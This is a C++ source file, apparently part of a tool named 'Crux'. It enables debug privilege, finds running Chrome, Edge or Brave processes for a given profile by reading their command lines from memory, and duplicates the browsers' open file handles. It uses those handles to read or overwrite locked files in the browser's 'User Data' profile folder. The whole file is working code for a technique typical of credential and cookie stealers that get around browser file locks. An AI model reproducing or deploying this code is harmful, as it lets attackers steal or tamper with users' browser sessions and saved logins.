#include "handle_dup.h"
#include <TlHelp32.h>

#ifndef STATUS_SUCCESS
#define STATUS_SUCCESS ((LONG)0x00000000L)
#endif
#ifndef STATUS_INFO_LENGTH_MISMATCH
#define STATUS_INFO_LENGTH_MISMATCH ((LONG)0xC0000004L)
#endif
#ifndef DUPLICATE_SAME_ACCESS
#define DUPLICATE_SAME_ACCESS 0x00000002
#endif

typedef LONG NTSTATUS;

typedef struct _CRUX_UNICODE_STRING {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR  Buffer;
} CRUX_UNICODE_STRING;

typedef struct _CRUX_OBJECT_NAME_INFORMATION {
    CRUX_UNICODE_STRING Name;
} CRUX_OBJECT_NAME_INFORMATION;

typedef struct _CRUX_SYSTEM_HANDLE_TABLE_ENTRY_INFO_EX {
    PVOID     Object;
    ULONG_PTR UniqueProcessId;
    ULONG_PTR HandleValue;
    ULONG     GrantedAccess;
    USHORT    CreatorBackTraceIndex;
    USHORT    ObjectTypeIndex;
    ULONG     HandleAttributes;
    ULONG     Reserved;
} CRUX_SYSTEM_HANDLE_TABLE_ENTRY_INFO_EX;

typedef struct _CRUX_SYSTEM_HANDLE_INFORMATION_EX {
    ULONG_PTR NumberOfHandles;
    ULONG_PTR Reserved;
    CRUX_SYSTEM_HANDLE_TABLE_ENTRY_INFO_EX Handles[1];
} CRUX_SYSTEM_HANDLE_INFORMATION_EX;

typedef NTSTATUS (NTAPI* NtQuerySystemInformation_t)(ULONG, PVOID, ULONG, PULONG);
typedef NTSTATUS (NTAPI* NtDuplicateObject_t)(HANDLE, HANDLE, HANDLE, PHANDLE, ACCESS_MASK, ULONG, ULONG);
typedef NTSTATUS (NTAPI* NtQueryObject_t)(HANDLE, ULONG, PVOID, ULONG, PULONG);
typedef NTSTATUS (NTAPI* NtQueryInformationProcess_t)(HANDLE, ULONG, PVOID, ULONG, PULONG);

static const ULONG SystemExtendedHandleInformation = 64;
static const ULONG ObjectNameInformation = 1;
static const ULONG ProcessCommandLineInformation = 60;
static const DWORD HD_QUERY_NAME_MS = 80;
static const DWORD HD_FILE_SCAN_MS = 20000;

struct CruxHdSession {
    BYTE* hBuf;
    DWORD hBufSize;
    ULONG_PTR numHandles;
    DWORD browserPids[256];
    int pidCount;
    WCHAR procName[64];
    BOOL valid;
};

static CruxHdSession g_hdSession = {};
static WCHAR g_profilePath[MAX_PATH * 2] = {};
static WCHAR g_profileDirName[128] = {};

const WCHAR* CruxBrowserExeName(const WCHAR* browser) {
    if (!browser) return L"chrome.exe";
    if (WStrCmpI(browser, L"msedge") == 0 || WStrCmpI(browser, L"edge") == 0)
        return L"msedge.exe";
    if (WStrCmpI(browser, L"brave") == 0)
        return L"brave.exe";
    return L"chrome.exe";
}

void CruxHandleDupResetSession() {
    if (g_hdSession.hBuf) {
        VirtualFree(g_hdSession.hBuf, 0, MEM_RELEASE);
        g_hdSession.hBuf = nullptr;
    }
    g_hdSession.hBufSize = 0;
    g_hdSession.numHandles = 0;
    g_hdSession.pidCount = 0;
    g_hdSession.procName[0] = 0;
    g_hdSession.valid = FALSE;
}

void CruxHandleDupSetProfilePath(const WCHAR* profilePath) {
    g_profilePath[0] = 0;
    g_profileDirName[0] = 0;
    if (!profilePath || !profilePath[0]) return;

    WStrCopy(g_profilePath, profilePath);
    SIZE_T len = WStrLen(g_profilePath);
    while (len > 0 && (g_profilePath[len - 1] == L'\\' || g_profilePath[len - 1] == L'/'))
        g_profilePath[--len] = 0;

    for (SIZE_T i = len; i > 0; i--) {
        if (g_profilePath[i - 1] == L'\\' || g_profilePath[i - 1] == L'/') {
            WStrCopy(g_profileDirName, g_profilePath + i);
            return;
        }
    }
    WStrCopy(g_profileDirName, g_profilePath);
}

BOOL CruxTryEnableDebugPrivilege() {
    HANDLE tok = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &tok))
        return FALSE;

    LUID luid;
    if (!LookupPrivilegeValueW(nullptr, L"SeDebugPrivilege", &luid)) {
        CloseHandle(tok);
        return FALSE;
    }

    TOKEN_PRIVILEGES tp = {};
    tp.PrivilegeCount = 1;
    tp.Privileges[0].Luid = luid;
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;

    BOOL ok = AdjustTokenPrivileges(tok, FALSE, &tp, sizeof(tp), nullptr, nullptr);
    DWORD err = GetLastError();
    CloseHandle(tok);
    return ok && err == ERROR_SUCCESS;
}

static const WCHAR* WStrFindI(const WCHAR* hay, const WCHAR* needle) {
    if (!needle || !*needle) return hay;
    SIZE_T nlen = WStrLen(needle);
    for (const WCHAR* p = hay; *p; p++) {
        SIZE_T i = 0;
        for (; i < nlen && p[i]; i++) {
            if (WLower(p[i]) != WLower(needle[i])) break;
        }
        if (i == nlen) return p;
    }
    return nullptr;
}

static void ToLowerPathSuffix(const WCHAR* src, WCHAR* dst, SIZE_T dstCap) {
    SIZE_T o = 0;
    for (; *src && o + 1 < dstCap; src++) {
        WCHAR c = *src;
        if (c == L'/') c = L'\\';
        dst[o++] = WLower(c);
    }
    dst[o] = 0;
}

static BOOL BuildPathSuffix(const WCHAR* filePath, WCHAR* suffixOut, SIZE_T cap) {
    static const WCHAR marker[] = L"\\user data\\";
    WCHAR lower[MAX_PATH * 2];
    ToLowerPathSuffix(filePath, lower, MAX_PATH * 2);

    const WCHAR* pos = WStrFindI(lower, marker);
    if (!pos) {
        for (const WCHAR* p = lower; *p; p++) {
            if (p[0] == L'\\' && WLower(p[1]) == L'u' && WStrFindI(p, marker))
                { pos = WStrFindI(p, marker); break; }
        }
    }
    if (!pos) return FALSE;

    SIZE_T n = WStrLen(pos);
    if (n >= cap) n = cap - 1;
    for (SIZE_T i = 0; i < n; i++) suffixOut[i] = pos[i];
    suffixOut[n] = 0;
    return suffixOut[0] != 0;
}

static WCHAR* HdReadProcessCommandLine(DWORD pid) {
    HANDLE hProc = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION | PROCESS_VM_READ, FALSE, pid);
    if (!hProc)
        hProc = OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ, FALSE, pid);
    if (!hProc) return nullptr;

    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    auto pNtQIP = (NtQueryInformationProcess_t)GetProcAddress(ntdll, "NtQueryInformationProcess");
    if (!pNtQIP) { CloseHandle(hProc); return nullptr; }

    ULONG need = 0;
    pNtQIP(hProc, ProcessCommandLineInformation, nullptr, 0, &need);
    ULONG bufSize = need + 4096;
    if (bufSize < 512) bufSize = 512;

    BYTE* buf = (BYTE*)HeapAllocBytes(bufSize);
    if (!buf) { CloseHandle(hProc); return nullptr; }

    ULONG retLen = 0;
    NTSTATUS st = pNtQIP(hProc, ProcessCommandLineInformation, buf, bufSize, &retLen);
    if (st < 0) {
        HeapFreeBytes(buf);
        CloseHandle(hProc);
        return nullptr;
    }

    auto* us = (CRUX_UNICODE_STRING*)buf;
    if (!us->Length) {
        HeapFreeBytes(buf);
        CloseHandle(hProc);
        return nullptr;
    }

    DWORD charLen = us->Length / sizeof(WCHAR);
    WCHAR* out = (WCHAR*)HeapAllocBytes((SIZE_T)(charLen + 1) * sizeof(WCHAR));
    if (!out) { HeapFreeBytes(buf); CloseHandle(hProc); return nullptr; }

    BOOL copied = FALSE;
    if (us->Buffer) {
        SIZE_T read = 0;
        if (ReadProcessMemory(hProc, us->Buffer, out, (SIZE_T)us->Length, &read) && read > 0) {
            copied = TRUE;
            charLen = (DWORD)(read / sizeof(WCHAR));
        } else {
            BYTE* local = buf + sizeof(CRUX_UNICODE_STRING);
            if ((BYTE*)us->Buffer >= buf && (BYTE*)us->Buffer < buf + bufSize) {
                MemCopy(out, us->Buffer, us->Length);
                copied = TRUE;
            } else if ((ULONG_PTR)us->Buffer < bufSize) {
                MemCopy(out, local, us->Length);
                copied = TRUE;
            }
        }
    }

    HeapFreeBytes(buf);
    CloseHandle(hProc);
    if (!copied) { HeapFreeBytes(out); return nullptr; }
    out[charLen] = 0;
    return out;
}

static BOOL HdPidMatchesProfile(DWORD pid) {
    if (!g_profileDirName[0]) return TRUE;

    WCHAR* cmd = HdReadProcessCommandLine(pid);
    if (!cmd) return TRUE;

    WCHAR cmdLower[MAX_PATH * 8];
    SIZE_T o = 0;
    for (SIZE_T i = 0; cmd[i] && o + 1 < MAX_PATH * 8; i++)
        cmdLower[o++] = WLower(cmd[i]);
    cmdLower[o] = 0;

    WCHAR dirLower[128];
    for (SIZE_T i = 0; g_profileDirName[i] && i + 1 < 128; i++)
        dirLower[i] = WLower(g_profileDirName[i]);
    dirLower[WStrLen(g_profileDirName)] = 0;

    WCHAR marker[160];
    WStrCopy(marker, L"--profile-directory=");
    WStrCat(marker, dirLower);

    BOOL match = WStrFindI(cmdLower, marker) != nullptr;
    if (!match) {
        WCHAR pathFrag[192];
        WStrCopy(pathFrag, L"\\user data\\");
        WStrCat(pathFrag, dirLower);
        match = WStrFindI(cmdLower, pathFrag) != nullptr;
    }
    if (!match && WStrCmpI(dirLower, L"default") == 0)
        match = WStrFindI(cmdLower, L"--profile-directory") == nullptr;

    HeapFreeBytes(cmd);
    return match;
}

struct HdQueryNameCtx {
    HANDLE handle;
    BYTE   buffer[2048];
    ULONG  length;
    BOOL   success;
};

static DWORD WINAPI HdQueryNameProc(LPVOID param) {
    auto* ctx = (HdQueryNameCtx*)param;
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    auto pNtQueryObject = (NtQueryObject_t)GetProcAddress(ntdll, "NtQueryObject");
    if (!pNtQueryObject) return 1;
    ctx->success = pNtQueryObject(ctx->handle, ObjectNameInformation,
                                  ctx->buffer, sizeof(ctx->buffer), &ctx->length) >= 0;
    return 0;
}

static BOOL HdGetObjectName(HANDLE h, WCHAR* nameBuf, SIZE_T nameBufChars) {
    HdQueryNameCtx ctx = {};
    ctx.handle = h;
    HANDLE th = CreateThread(nullptr, 0, HdQueryNameProc, &ctx, 0, nullptr);
    if (!th) return FALSE;
    DWORD wait = WaitForSingleObject(th, HD_QUERY_NAME_MS);
    if (wait == WAIT_TIMEOUT) {
        TerminateThread(th, 0);
        CloseHandle(th);
        return FALSE;
    }
    CloseHandle(th);
    if (!ctx.success) return FALSE;
    auto* info = (CRUX_OBJECT_NAME_INFORMATION*)ctx.buffer;
    if (!info->Name.Length || !info->Name.Buffer) return FALSE;
    DWORD charLen = info->Name.Length / sizeof(WCHAR);
    if ((SIZE_T)charLen >= nameBufChars) return FALSE;
    for (DWORD i = 0; i < charLen; i++) nameBuf[i] = info->Name.Buffer[i];
    nameBuf[charLen] = 0;
    return TRUE;
}

static BOOL HdRefreshSession(const WCHAR* browserProcName) {
    if (!browserProcName || !browserProcName[0]) return FALSE;
    if (g_hdSession.valid && WStrCmpI(g_hdSession.procName, browserProcName) == 0)
        return TRUE;

    CruxHandleDupResetSession();
    WStrCopy(g_hdSession.procName, browserProcName);

    DWORD myPid = GetCurrentProcessId();
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap != INVALID_HANDLE_VALUE) {
        PROCESSENTRY32W pe = {};
        pe.dwSize = sizeof(pe);
        if (Process32FirstW(snap, &pe)) {
            do {
                if (WStrCmpI(pe.szExeFile, browserProcName) == 0 && pe.th32ProcessID != myPid) {
                    if (HdPidMatchesProfile(pe.th32ProcessID) &&
                        g_hdSession.pidCount < 256) {
                        g_hdSession.browserPids[g_hdSession.pidCount++] = pe.th32ProcessID;
                    }
                }
            } while (Process32NextW(snap, &pe));
        }
        CloseHandle(snap);
    }
    if (g_profileDirName[0] && g_hdSession.pidCount == 0) {
        WCHAR savedDir[128];
        WStrCopy(savedDir, g_profileDirName);
        g_profileDirName[0] = 0;

        snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if (snap != INVALID_HANDLE_VALUE) {
            PROCESSENTRY32W pe = {};
            pe.dwSize = sizeof(pe);
            if (Process32FirstW(snap, &pe)) {
                do {
                    if (WStrCmpI(pe.szExeFile, browserProcName) == 0 && pe.th32ProcessID != myPid) {
                        if (g_hdSession.pidCount < 256)
                            g_hdSession.browserPids[g_hdSession.pidCount++] = pe.th32ProcessID;
                    }
                } while (Process32NextW(snap, &pe));
            }
            CloseHandle(snap);
        }
        WStrCopy(g_profileDirName, savedDir);
    }

    if (g_hdSession.pidCount == 0) return FALSE;

    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    auto pNtQSI = (NtQuerySystemInformation_t)GetProcAddress(ntdll, "NtQuerySystemInformation");
    if (!pNtQSI) return FALSE;

    DWORD bufSize = 4 * 1024 * 1024;
    for (int attempt = 0; attempt < 4; attempt++) {
        BYTE* hBuf = (BYTE*)VirtualAlloc(nullptr, bufSize, MEM_COMMIT, PAGE_READWRITE);
        if (!hBuf) return FALSE;
        ULONG retLen = 0;
        NTSTATUS status = pNtQSI(SystemExtendedHandleInformation, hBuf, bufSize, &retLen);
        if (status == STATUS_INFO_LENGTH_MISMATCH) {
            VirtualFree(hBuf, 0, MEM_RELEASE);
            if (retLen > bufSize) bufSize = retLen + (256 * 1024);
            else bufSize *= 2;
            continue;
        }
        if (status < 0) {
            VirtualFree(hBuf, 0, MEM_RELEASE);
            return FALSE;
        }
        g_hdSession.hBuf = hBuf;
        g_hdSession.hBufSize = bufSize;
        auto* info = (CRUX_SYSTEM_HANDLE_INFORMATION_EX*)hBuf;
        g_hdSession.numHandles = info->NumberOfHandles;
        g_hdSession.valid = TRUE;
        return TRUE;
    }
    return FALSE;
}

static BOOL HdPidIsBrowser(DWORD pid) {
    for (int j = 0; j < g_hdSession.pidCount; j++) {
        if (g_hdSession.browserPids[j] == pid) return TRUE;
    }
    return FALSE;
}

static BOOL HdSuffixMatches(const WCHAR* objSuffix, const WCHAR* targetSuffix) {
    if (WStrCmpI(objSuffix, targetSuffix) == 0) return TRUE;

    WCHAR fileName[128];
    const WCHAR* slash = nullptr;
    for (const WCHAR* p = targetSuffix; *p; p++) {
        if (*p == L'\\') slash = p;
    }
    if (!slash) return FALSE;
    WStrCopy(fileName, slash + 1);

    SIZE_T objLen = WStrLen(objSuffix);
    SIZE_T nameLen = WStrLen(fileName);
    if (objLen < nameLen) return FALSE;
    const WCHAR* tail = objSuffix + (objLen - nameLen);
    if (WStrCmpI(tail, fileName) != 0) return FALSE;

    if (g_profileDirName[0]) {
        WCHAR profFrag[160];
        WStrCopy(profFrag, L"\\");
        WStrCat(profFrag, g_profileDirName);
        WStrCat(profFrag, L"\\");
        return WStrFindI(objSuffix, profFrag) != nullptr;
    }
    return WStrFindI(objSuffix, targetSuffix) != nullptr;
}

static HANDLE HdOpenDupHandleForPath(const WCHAR* browserProcName, const WCHAR* filePath, BOOL needWrite) {
    WCHAR targetSuffix[MAX_PATH * 2];
    if (!BuildPathSuffix(filePath, targetSuffix, MAX_PATH * 2)) return nullptr;
    if (!HdRefreshSession(browserProcName)) return nullptr;

    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    auto pNtDup = (NtDuplicateObject_t)GetProcAddress(ntdll, "NtDuplicateObject");
    if (!pNtDup) return nullptr;

    auto* info = (CRUX_SYSTEM_HANDLE_INFORMATION_EX*)g_hdSession.hBuf;
    HANDLE myProc = GetCurrentProcess();
    HANDLE procCache[64] = {};
    DWORD  cachePid[64] = {};
    int cacheCount = 0;
    DWORD t0 = GetTickCount();
    DWORD myPid = GetCurrentProcessId();
    static const WCHAR marker[] = L"\\user data\\";
    HANDLE bestH = nullptr;

    for (ULONG_PTR i = 0; i < g_hdSession.numHandles; i++) {
        if (GetTickCount() - t0 > HD_FILE_SCAN_MS) break;

        auto& entry = info->Handles[i];
        DWORD pid = (DWORD)entry.UniqueProcessId;
        if (pid == myPid || !HdPidIsBrowser(pid)) continue;

        HANDLE srcProc = nullptr;
        for (int j = 0; j < cacheCount; j++) {
            if (cachePid[j] == pid) { srcProc = procCache[j]; break; }
        }
        if (!srcProc) {
            srcProc = OpenProcess(PROCESS_DUP_HANDLE, FALSE, pid);
            if (!srcProc) continue;
            if (cacheCount < 64) {
                procCache[cacheCount] = srcProc;
                cachePid[cacheCount] = pid;
                cacheCount++;
            }
        }

        HANDLE dupH = nullptr;
        if (pNtDup(srcProc, (HANDLE)entry.HandleValue, myProc, &dupH, 0, 0, DUPLICATE_SAME_ACCESS) < 0 || !dupH)
            continue;

        if (GetFileType(dupH) != FILE_TYPE_DISK) {
            CloseHandle(dupH);
            continue;
        }

        WCHAR objName[1024] = {};
        if (!HdGetObjectName(dupH, objName, 1024)) {
            CloseHandle(dupH);
            continue;
        }

        WCHAR objLower[MAX_PATH * 2];
        ToLowerPathSuffix(objName, objLower, MAX_PATH * 2);
        const WCHAR* objSuffix = WStrFindI(objLower, marker);
        if (!objSuffix) {
            CloseHandle(dupH);
            continue;
        }

        if (!HdSuffixMatches(objSuffix, targetSuffix)) {
            CloseHandle(dupH);
            continue;
        }

        if (needWrite) {
            const ULONG writeMask = 0x0002u | 0x0004u | 0x40000000u;
            if (entry.GrantedAccess & writeMask) {
                for (int j = 0; j < cacheCount; j++) {
                    if (procCache[j] != srcProc) CloseHandle(procCache[j]);
                }
                if (bestH) CloseHandle(bestH);
                return dupH;
            }
            if (!bestH) bestH = dupH;
            else CloseHandle(dupH);
            continue;
        }

        for (int j = 0; j < cacheCount; j++) {
            if (procCache[j] != srcProc) CloseHandle(procCache[j]);
        }
        if (bestH) CloseHandle(bestH);
        return dupH;
    }

    for (int j = 0; j < cacheCount; j++)
        CloseHandle(procCache[j]);
    return bestH;
}

BOOL CruxReadFileViaHandleDup(const WCHAR* browserProcName, const WCHAR* filePath,
                              BYTE** outBuf, DWORD* outSize) {
    *outBuf = nullptr;
    *outSize = 0;
    if (!browserProcName || !filePath) return FALSE;

    CruxTryEnableDebugPrivilege();
    HANDLE dupH = HdOpenDupHandleForPath(browserProcName, filePath, FALSE);
    if (!dupH) return FALSE;

    LARGE_INTEGER fileSize = {};
    if (!GetFileSizeEx(dupH, &fileSize) || fileSize.QuadPart < 1 ||
        fileSize.QuadPart > 50LL * 1024 * 1024) {
        CloseHandle(dupH);
        return FALSE;
    }

    DWORD fSize = (DWORD)fileSize.QuadPart;
    BYTE* data = (BYTE*)HeapAllocBytes(fSize + 1);
    if (!data) {
        CloseHandle(dupH);
        return FALSE;
    }

    DWORD br = 0;
    SetFilePointer(dupH, 0, nullptr, FILE_BEGIN);
    if (!ReadFile(dupH, data, fSize, &br, nullptr) || br == 0) {
        HeapFreeBytes(data);
        CloseHandle(dupH);
        return FALSE;
    }

    data[br] = 0;
    CloseHandle(dupH);
    *outBuf = data;
    *outSize = br;
    return TRUE;
}

BOOL CruxWriteFileViaHandleDup(const WCHAR* browserProcName, const WCHAR* filePath,
                               const void* data, DWORD size) {
    if (!browserProcName || !filePath || !data || size == 0) return FALSE;

    CruxTryEnableDebugPrivilege();
    HANDLE dupH = HdOpenDupHandleForPath(browserProcName, filePath, TRUE);
    if (!dupH) return FALSE;

    DWORD written = 0;
    SetFilePointer(dupH, 0, nullptr, FILE_BEGIN);
    BOOL ok = WriteFile(dupH, data, size, &written, nullptr);
    if (ok) SetEndOfFile(dupH);
    CloseHandle(dupH);
    return ok && written == size;
}
